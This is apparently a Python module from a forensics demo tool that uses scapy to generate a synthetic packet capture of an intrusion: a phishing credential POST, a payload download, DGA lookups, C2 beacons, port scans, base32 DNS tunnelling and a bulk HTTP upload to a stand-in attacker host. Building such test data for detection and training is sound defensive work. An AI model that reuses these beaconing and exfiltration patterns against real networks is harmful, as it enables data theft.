"""Synthetic packet capture from the workstation's network segment (SPAN port)."""

from __future__ import annotations

import base64
import random
from pathlib import Path

from retrace.analyzers.pcap import quiet_scapy
from retrace.demo.constants import (
    ATTACKER_IP,
    BEACON_INTERVAL,
    C2_DOMAIN,
    DNS_SERVER,
    GATE_UA,
    PHISH_DOMAIN,
    VICTIM_PASSWORD,
    VICTIM_USER,
    WEB01_IP,
    WORKSTATION,
    WORKSTATION_IP,
    at,
)

BENIGN_HOSTS = {
    "github.com": "192.0.2.110", "stackoverflow.com": "192.0.2.120", "docs.python.org": "192.0.2.130",
    "en.wikipedia.org": "192.0.2.140", "news.ycombinator.com": "192.0.2.150", "update.apple.example": "192.0.2.160",
}
MAC_WS, MAC_GW = "a4:83:e7:12:34:56", "00:1c:73:aa:bb:01"
SEG = 16000  # captured with TSO offload, so segments exceed the MTU


class _Builder:
    def __init__(self, rng: random.Random):
        quiet_scapy()
        from scapy.layers.dns import DNS, DNSQR, DNSRR
        from scapy.layers.inet import IP, TCP, UDP
        from scapy.layers.l2 import Ether
        from scapy.packet import Raw

        self.DNS, self.DNSQR, self.DNSRR = DNS, DNSQR, DNSRR
        self.IP, self.TCP, self.UDP, self.Ether, self.Raw = IP, TCP, UDP, Ether, Raw
        self.rng = rng
        self.pkts = []

    def _push(self, pkt, ts: float) -> None:
        pkt.time = ts
        self.pkts.append(pkt)

    def _eth(self, src_ip: str):
        out = src_ip == WORKSTATION_IP
        return self.Ether(src=MAC_WS if out else MAC_GW, dst=MAC_GW if out else MAC_WS)

    def dns(self, ts: float, qname: str, answer: str | None, *, qtype: str = "A", nx: bool = False) -> None:
        qid, sport = self.rng.randint(1, 65535), self.rng.randint(49152, 65535)
        q = self._eth(WORKSTATION_IP) / self.IP(src=WORKSTATION_IP, dst=DNS_SERVER) / self.UDP(sport=sport, dport=53) / \
            self.DNS(id=qid, rd=1, qd=self.DNSQR(qname=qname, qtype=qtype))
        self._push(q, ts)
        if nx:
            resp = self.DNS(id=qid, qr=1, rd=1, ra=1, rcode=3, qd=self.DNSQR(qname=qname, qtype=qtype))
        elif answer:
            resp = self.DNS(id=qid, qr=1, rd=1, ra=1, qd=self.DNSQR(qname=qname, qtype=qtype),
                            an=self.DNSRR(rrname=qname, type="A", ttl=300, rdata=answer))
        else:
            return
        r = self._eth(DNS_SERVER) / self.IP(src=DNS_SERVER, dst=WORKSTATION_IP) / self.UDP(sport=53, dport=sport) / resp
        self._push(r, ts + 0.012)

    def tcp_session(self, ts: float, dst: str, dport: int, request: bytes = b"", response_bytes: int = 0,
                    upload_bytes: int = 0, src: str = WORKSTATION_IP) -> float:
        sport = self.rng.randint(49152, 65535)
        seq, ack = self.rng.randint(1, 2**31), self.rng.randint(1, 2**31)
        IP, TCP, Raw = self.IP, self.TCP, self.Raw
        self._push(self._eth(src) / IP(src=src, dst=dst) / TCP(sport=sport, dport=dport, flags="S", seq=seq), ts)
        self._push(self._eth(dst) / IP(src=dst, dst=src) / TCP(sport=dport, dport=sport, flags="SA", seq=ack,
                                                              ack=seq + 1), ts + 0.03)
        t = ts + 0.031
        self._push(self._eth(src) / IP(src=src, dst=dst) / TCP(sport=sport, dport=dport, flags="A", seq=seq + 1,
                                                              ack=ack + 1), t)
        seq += 1
        if request:
            t += 0.001
            self._push(self._eth(src) / IP(src=src, dst=dst) / TCP(sport=sport, dport=dport, flags="PA", seq=seq,
                                                                  ack=ack + 1) / Raw(request), t)
            seq += len(request)
        sent = 0
        while sent < upload_bytes:
            n = min(SEG, upload_bytes - sent)
            t += 0.004
            self._push(self._eth(src) / IP(src=src, dst=dst) / TCP(sport=sport, dport=dport, flags="A", seq=seq,
                                                                  ack=ack + 1) / Raw(self.rng.randbytes(n)), t)
            seq += n
            sent += n
        got = 0
        rseq = ack + 1
        body = response_bytes or 180
        while got < body:
            n = min(SEG, body - got)
            t += 0.006
            payload = (b"HTTP/1.1 200 OK\r\nContent-Type: application/octet-stream\r\n\r\n" if got == 0 else b"")
            payload += self.rng.randbytes(max(0, n - len(payload)))
            self._push(self._eth(dst) / IP(src=dst, dst=src) / TCP(sport=dport, dport=sport, flags="PA", seq=rseq,
                                                                  ack=seq) / Raw(payload), t)
            rseq += len(payload)
            got += n
        t += 0.01
        self._push(self._eth(src) / IP(src=src, dst=dst) / TCP(sport=sport, dport=dport, flags="FA", seq=seq,
                                                              ack=rseq), t)
        return t

    def syn(self, ts: float, dst: str, dport: int) -> None:
        sport = self.rng.randint(49152, 65535)
        self._push(self._eth(WORKSTATION_IP) / self.IP(src=WORKSTATION_IP, dst=dst) /
                   self.TCP(sport=sport, dport=dport, flags="S", seq=self.rng.randint(1, 2**31)), ts)


def _http(method: str, host: str, target: str, ua: str, body: bytes = b"", extra: str = "") -> bytes:
    head = (f"{method} {target} HTTP/1.1\r\nHost: {host}\r\nUser-Agent: {ua}\r\nAccept: */*\r\n{extra}"
            + (f"Content-Type: application/x-www-form-urlencoded\r\nContent-Length: {len(body)}\r\n" if body else "")
            + "\r\n")
    return head.encode() + body


SAFARI = "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_6) AppleWebKit/605.1.15 (KHTML, like Gecko) Chrome/131.0 Safari/537.36"


def write_pcap(path: Path, rng: random.Random) -> dict:
    from scapy.utils import wrpcap

    b = _Builder(rng)
    start, end = at(9, 0).timestamp(), at(10, 30).timestamp()

    # benign background browsing: irregular timing, TLS to well-known sites
    t = start + 20
    while t < end:
        host = rng.choice(list(BENIGN_HOSTS))
        b.dns(t, host, BENIGN_HOSTS[host])
        b.tcp_session(t + 0.05, BENIGN_HOSTS[host], 443, request=rng.randbytes(517),
                      response_bytes=rng.randint(4000, 90000))
        t += rng.expovariate(1 / 95)

    # 09:14 phishing page and credential submission (plain HTTP)
    t = at(9, 14, 3).timestamp()
    b.dns(t, PHISH_DOMAIN, ATTACKER_IP)
    b.tcp_session(t + 0.1, ATTACKER_IP, 80, _http("GET", PHISH_DOMAIN, f"/sso/login?u={VICTIM_USER}", SAFARI),
                  response_bytes=14200)
    form = f"username={VICTIM_USER}&password={VICTIM_PASSWORD}&remember=on".encode()
    b.tcp_session(at(9, 14, 50).timestamp(), ATTACKER_IP, 80,
                  _http("POST", PHISH_DOMAIN, "/sso/verify", SAFARI, form,
                        extra=f"Referer: http://{PHISH_DOMAIN}/sso/login?u={VICTIM_USER}\r\n"), response_bytes=3100)

    # 09:15 payload download from the C2 domain
    t = at(9, 15, 8).timestamp()
    b.dns(t, C2_DOMAIN, ATTACKER_IP)
    b.tcp_session(t + 0.1, ATTACKER_IP, 80, _http("GET", C2_DOMAIN, "/dl/AcmeSync_Update.pkg", SAFARI),
                  response_bytes=2_483_712)

    # 09:16 implant cycles through DGA fallbacks before reaching its primary C2
    t = at(9, 16, 2).timestamp()
    for _ in range(12):
        label = "".join(rng.choice("abcdefghijklmnopqrstuvwxyz0123456789") for _ in range(rng.randint(12, 16)))
        b.dns(t, f"{label}.{rng.choice(['com', 'net', 'top', 'xyz'])}", None, nx=True)
        t += rng.uniform(0.3, 1.5)

    # 09:18 onward: beacon every ~60 s, DNS refreshed every 5 check-ins
    t0 = at(9, 18, 0).timestamp()
    beacons = 0
    k = 0
    while t0 + k * BEACON_INTERVAL < end - 30:
        ts = t0 + k * BEACON_INTERVAL + rng.uniform(-1.2, 1.2)
        if k % 5 == 0:
            b.dns(ts - 0.2, C2_DOMAIN, ATTACKER_IP)
        b.tcp_session(ts, ATTACKER_IP, 80, _http("GET", C2_DOMAIN, f"/gate.php?id={WORKSTATION}&s={k}", GATE_UA),
                      response_bytes=rng.randint(90, 260))
        beacons += 1
        k += 1

    # 09:40 internal discovery: vertical scan of web01 + horizontal sweep of SSH
    t = at(9, 40, 5).timestamp()
    ports = [21, 22, 23, 25, 53, 80, 110, 111, 135, 139, 143, 443, 445, 993, 995, 1433, 1521, 2049, 3306, 3389,
             5432, 5900, 6379, 8080, 8443, 9200]
    for p in ports:
        b.syn(t, WEB01_IP, p)
        t += rng.uniform(0.02, 0.08)
    for host in range(1, 25):
        b.syn(t, f"10.20.0.{host}", 22)
        t += rng.uniform(0.02, 0.08)

    # 10:03 DNS tunnelling: base32-encoded chunks as sub-domain labels
    t = at(10, 3, 10).timestamp()
    secret = rng.randbytes(40 * 18)
    for i in range(40):
        chunk = base64.b32encode(secret[i * 18:(i + 1) * 18]).decode().rstrip("=").lower()
        b.dns(t, f"{chunk}.{i:03d}.t.{C2_DOMAIN}", None, qtype="TXT")
        t += rng.uniform(0.4, 1.4)

    # 10:10 bulk upload over HTTP on 8443
    exfil = 6_200_000
    b.tcp_session(at(10, 10, 4).timestamp(), ATTACKER_IP, 8443,
                  _http("POST", C2_DOMAIN, f"/upload?id={WORKSTATION}", GATE_UA,
                        extra="Content-Type: application/zip\r\n"), upload_bytes=exfil, response_bytes=120)

    b.pkts.sort(key=lambda p: p.time)
    wrpcap(str(path), b.pkts)
    return {"packets": len(b.pkts), "beacons": beacons, "exfil_bytes": exfil}
